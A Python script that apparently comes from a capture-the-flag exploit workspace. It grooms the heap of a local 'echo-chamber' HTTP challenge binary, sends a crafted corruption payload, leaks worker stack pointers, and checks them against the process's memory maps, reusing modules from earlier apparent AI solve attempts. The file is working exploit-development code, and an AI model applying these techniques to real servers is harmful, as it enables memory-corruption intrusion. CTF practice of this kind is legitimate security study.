#!/usr/bin/env python3
from __future__ import annotations

import importlib.util
import os
import signal
import socket
import struct
import subprocess
import sys
import tempfile
import time
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]


def load(name: str, path: Path):
    spec = importlib.util.spec_from_file_location(name, path)
    mod = importlib.util.module_from_spec(spec)
    assert spec and spec.loader
    sys.modules[name] = mod
    spec.loader.exec_module(mod)  # type: ignore[union-attr]
    return mod


p9 = load("p9", ROOT / "solve" / "attempt-gpt-09" / "spirit_pthread_stack_leak.py")
p5 = load("p5", ROOT / "solve" / "attempt-gpt-05" / "stack_unlink_rop_rebuilt.py")
s52 = load("s52", ROOT / "solve" / "attempt-codex-52" / "source_self_rop_local.py")


def main() -> int:
    hb = int(os.environ.get("ECHO_HEAP_BASE", "0x55555555a000"), 0)
    handout = ROOT / "handout" / "pwn_echo-chamber"
    with tempfile.TemporaryDirectory(prefix="echo-reuse52-") as td:
        rd = Path(td)
        p9.write_copy_handout(handout, rd)
        env = os.environ.copy()
        env["GLIBC_TUNABLES"] = p9.TUNABLES
        proc = subprocess.Popen(["./chal"], cwd=rd, env=env, stdin=subprocess.DEVNULL, stdout=subprocess.DEVNULL, stderr=subprocess.PIPE, start_new_session=True)
        socks: list[socket.socket] = []
        try:
            p9.wait_server(proc)
            p9.prespawn()
            old_source_body = hb + 0x2740
            old_victim_body = old_source_body + p9.SOURCE_TO_VICTIM
            old_source = p9.blocked_post("/SRC23", -1, p9.SRC_MARKER); socks.append(old_source); time.sleep(0.03)
            for i in range(7): socks.append(p9.blocked_post(f"/FILLA{i}", 0x400, b"A")); time.sleep(0.005)
            old_victim = p9.blocked_post("/VICTIM15", p9.VICTIM_LEN, b"V" * p9.VICTIM_PRIME); socks.append(old_victim); time.sleep(0.03)
            for i in range(7): socks.append(p9.blocked_post(f"/FILLB{i}", 0x400, b"B")); time.sleep(0.005)
            old_trigger = p9.two_header_trigger(); socks.append(old_trigger); time.sleep(0.05)
            for i in range(7): socks.append(p9.blocked_post(f"/FILLC{i}", 0x400, b"C")); time.sleep(0.005)
            time.sleep(0.2)
            old_payload = p9.build_payload(old_source_body, old_victim_body)
            old_source.sendall(old_payload[len(p9.SRC_MARKER):]); time.sleep(0.05)
            old_trigger.sendall(b"\r\n")
            p9.recv_until(old_trigger, b"Try Harder.\n", limit=0x1000)

            # Create throwaway workers whose stack pointers will be echoed.
            leaksocks = []
            for i in range(8):
                s = p9.request_new_worker(i)
                socks.append(s); leaksocks.append(s); time.sleep(0.02)
            time.sleep(0.3)
            old_victim.sendall(b"D" * (p9.VICTIM_LEN - p9.VICTIM_PRIME))
            body = p9.recv_response(old_victim, timeout=5).split(b"\r\n\r\n", 1)[1]
            leaked_slots = [v - 0x28E0 for _off, v in p9.scan_stack_ptrs(body)]
            print("leaked slots:", ", ".join(f"{x:#x}" for x in leaked_slots[:8]))

            # Now create a fresh source/pad/trigger shape after destructive cleanup.
            source = s52.new_source(); socks.append(source); time.sleep(0.03)
            for i in range(7):
                socks.append(s52.new_filler(i)); time.sleep(0.02)
            pad = s52.new_pad(); socks.append(pad); time.sleep(0.02)
            for i in range(7, 14):
                socks.append(s52.new_filler(i)); time.sleep(0.02)
            trigger = s52.new_trigger(); socks.append(trigger); time.sleep(0.3)

            maps = p5.parse_maps(proc.pid)
            chal_base = p5.base_for(maps, "/chal")
            frames = p5.readn_frames(proc.pid, chal_base)
            srcs = [f for f in frames if int(f["length"]) == 0xFFFFFFFF and int(f["nread"]) == len(s52.SRC_MARK)]
            print("fresh sources:")
            for f in srcs:
                slot = int(f["data_slot"])
                print(f"  data={int(f['data']):#x} slot={slot:#x} matches_leak={slot in leaked_slots}")
            return 0
        finally:
            for s in socks:
                try: s.close()
                except OSError: pass
            if proc.poll() is None:
                try: os.killpg(proc.pid, signal.SIGKILL)
                except ProcessLookupError: pass
                try: proc.wait(timeout=1)
                except subprocess.TimeoutExpired: pass


if __name__ == "__main__":
    raise SystemExit(main())
